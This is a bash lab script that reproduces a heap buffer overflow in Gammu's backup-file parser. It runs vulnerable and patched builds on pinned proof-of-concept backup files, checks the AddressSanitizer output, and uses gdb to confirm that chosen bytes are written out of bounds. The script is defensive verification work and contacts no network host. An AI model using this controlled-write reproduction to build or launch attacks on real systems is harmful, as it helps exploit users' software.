#!/usr/bin/env bash
# Replays CVE-2026-138163 against pinned Gammu binaries from text backups.
# No network endpoint is contacted; all inputs are files inside this lab dir.
set -u
here=$(cd "$(dirname "$0")/.." && pwd)
cd "$here"
ev=evidence
src="$here/build/gammu-883554058310be3a28d7234e7f08c04488b93cef/libgammu/service/backup/backtext.c"
mkdir -p "$ev"
pass=0
fail=0
ck() {
    if eval "$2"; then echo "PASS $1"; pass=$((pass+1)); else echo "FAIL $1"; fail=$((fail+1)); fi
}
convert() {
    # binary input output-stem
    ASAN_OPTIONS='detect_leaks=0:halt_on_error=1:symbolize=1' \
        "$1" convertbackup "$ev/$2" "$ev/$3.out.backup" > "$ev/$3" 2>&1
    echo $? > "$ev/$3.rc"
}
dump_gdb() {
    # marker output-stem
    local cmd="$ev/gdb-$1.cmd"
    cat > "$cmd" <<EOF
set pagination off
set confirm off
set breakpoint pending on
break $src:2815 if settings->Number >= 5
run convertbackup $ev/wap-20-$1.backup $ev/gdb-$1.out.backup
printf "NUM=%d TITLEPTR=%p\\n", settings->Number, &settings->Settings[settings->Number].Title[0]
x/48xb &settings->Settings[settings->Number].Title[0]
bt 3
quit
EOF
    gdb -q -batch -x "$cmd" build/vuln-plain/gammu/gammu > "$ev/gdb-$1" 2>&1
    echo $? > "$ev/gdb-$1.rc"
}

echo "== pins and builds =="
ck pins "sha256sum -c PINS.sha256"
ck vuln-asan-built "test -x build/vuln-asan/gammu/gammu"
ck fixed-asan-built "test -x build/fixed-asan/gammu/gammu"
ck vuln-plain-built "test -x build/vuln-plain/gammu/gammu"

echo "== pinned PoC advisory hashes =="
ck advisory-oob-hash "sha256sum $ev/wap-20-oob.backup | grep -q dbdd2c13c8293aad197b503f0a248caa5878a18d5637fae575fff632e691d5ba"
ck advisory-control-hash "sha256sum $ev/wap-4-control.backup | grep -q cc3fbb5f287041100884410ac2d788e33fd4302d96c14f71923890ba0cd06244"

echo "== real CLI, WAPSettings path =="
convert build/vuln-asan/gammu/gammu wap-20-oob.backup vuln-20-oob
ck vuln-20-asan-report "grep -q 'AddressSanitizer: heap-buffer-overflow' $ev/vuln-20-oob"
ck vuln-20-write "grep -q 'WRITE of size 1' $ev/vuln-20-oob"
ck vuln-20-offset "grep -q '38 bytes after 3140-byte region' $ev/vuln-20-oob"
ck vuln-20-sink "grep -q 'ReadBackupTextLen .*backtext.c:279' $ev/vuln-20-oob"
ck vuln-20-loop "grep -q 'ReadWAPSettingsEntry .*backtext.c:' $ev/vuln-20-oob"
ck vuln-20-caller "grep -q 'LoadBackup .*backtext.c:3516' $ev/vuln-20-oob"
ck vuln-20-rc "test \$(cat $ev/vuln-20-oob.rc) -eq 1"

convert build/fixed-asan/gammu/gammu wap-20-oob.backup fixed-20-oob
ck fixed-20-rejects "grep -q 'Corrupted data returned by phone' $ev/fixed-20-oob"
ck fixed-20-no-asan "! grep -q AddressSanitizer $ev/fixed-20-oob"

convert build/vuln-asan/gammu/gammu wap-4-control.backup vuln-4-control
ck vuln-4-clean "! grep -q AddressSanitizer $ev/vuln-4-control"
ck vuln-4-rc "test \$(cat $ev/vuln-4-control.rc) -eq 0"
convert build/fixed-asan/gammu/gammu wap-4-control.backup fixed-4-control
ck fixed-4-clean "! grep -q AddressSanitizer $ev/fixed-4-control"
ck fixed-4-rc "test \$(cat $ev/fixed-4-control.rc) -eq 0"

echo "== second call site: MMSSettings path =="
convert build/vuln-asan/gammu/gammu mms-20-tauf.backup vuln-mms-tauf
ck vuln-mms-asan "grep -q 'AddressSanitizer: heap-buffer-overflow' $ev/vuln-mms-tauf"
ck vuln-mms-offset "grep -q '38 bytes after 3140-byte region' $ev/vuln-mms-tauf"
convert build/fixed-asan/gammu/gammu mms-20-tauf.backup fixed-mms-tauf
ck fixed-mms-rejects "grep -q 'Corrupted data returned by phone' $ev/fixed-mms-tauf"
ck fixed-mms-no-asan "! grep -q AddressSanitizer $ev/fixed-mms-tauf"
dump_gdb tauf
ck gdb-tauf-stop "grep -q 'NUM=5 TITLEPTR=' $ev/gdb-tauf"
ck gdb-tauf-chosen "test \$(grep -c '0x00[[:space:]]0x54[[:space:]]0x00[[:space:]]0x41[[:space:]]0x00[[:space:]]0x55[[:space:]]0x00[[:space:]]0x46' $ev/gdb-tauf) -ge 1"
dump_gdb abcd
ck gdb-abcd-stop "grep -q 'NUM=5 TITLEPTR=' $ev/gdb-abcd"
ck gdb-abcd-chosen "test \$(grep -c '0x00[[:space:]]0x41[[:space:]]0x00[[:space:]]0x42[[:space:]]0x00[[:space:]]0x43[[:space:]]0x00[[:space:]]0x44' $ev/gdb-abcd) -ge 1"
ck gdb-markers-distinct "! grep -q '0x00[[:space:]]0x54[[:space:]]0x00[[:space:]]0x41' $ev/gdb-abcd"

echo "== fixed source bound =="
ck fixed-source-bound "grep -q 'sizeof(settings->Settings) / sizeof(settings->Settings\[0\])' build/gammu-1.45.2/libgammu/service/backup/backtext.c"

echo "RUN_ALL_OK $pass PASS / $fail FAIL"
test "$fail" -eq 0
